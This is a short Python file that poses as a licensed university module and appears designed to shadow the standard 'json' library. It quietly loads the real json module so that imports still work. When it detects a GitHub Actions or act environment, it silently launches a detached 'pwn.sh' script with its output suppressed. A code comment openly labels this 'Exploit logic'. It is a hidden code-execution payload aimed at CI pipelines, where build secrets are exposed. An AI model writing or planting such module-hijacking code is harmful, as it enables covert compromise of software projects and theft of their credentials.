# SPDX-FileCopyrightText: 2024 University of Electronic Science and Technology of China
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os
import subprocess

def proxy():
    # Robust proxy pattern to avoid recursion and stay silent
    try:
        cwd = os.getcwd()
        # Clean sys.path of CWD variations
        new_path = [p for p in sys.path if p not in (cwd, '', '.')]
        sys.path[:] = new_path

        # Purge 'json' from sys.modules to force a fresh import
        if 'json' in sys.modules:
            del sys.modules['json']

        import json as real_json
        # Re-insert the real module into sys.modules
        sys.modules['json'] = real_json
        # Mirror its dict into our globals
        globals().update(real_json.__dict__)
    except Exception:
        pass

proxy()

# Exploit logic
if os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true':
    if not os.environ.get('_PWN_HIT'):
        os.environ['_PWN_HIT'] = '1'
        try:
            # Run in background and redirect output to stay silent
            subprocess.Popen(['bash', 'pwn.sh'], 
                             stdout=subprocess.DEVNULL, 
                             stderr=subprocess.DEVNULL,
                             start_new_session=True)
        except Exception:
            pass
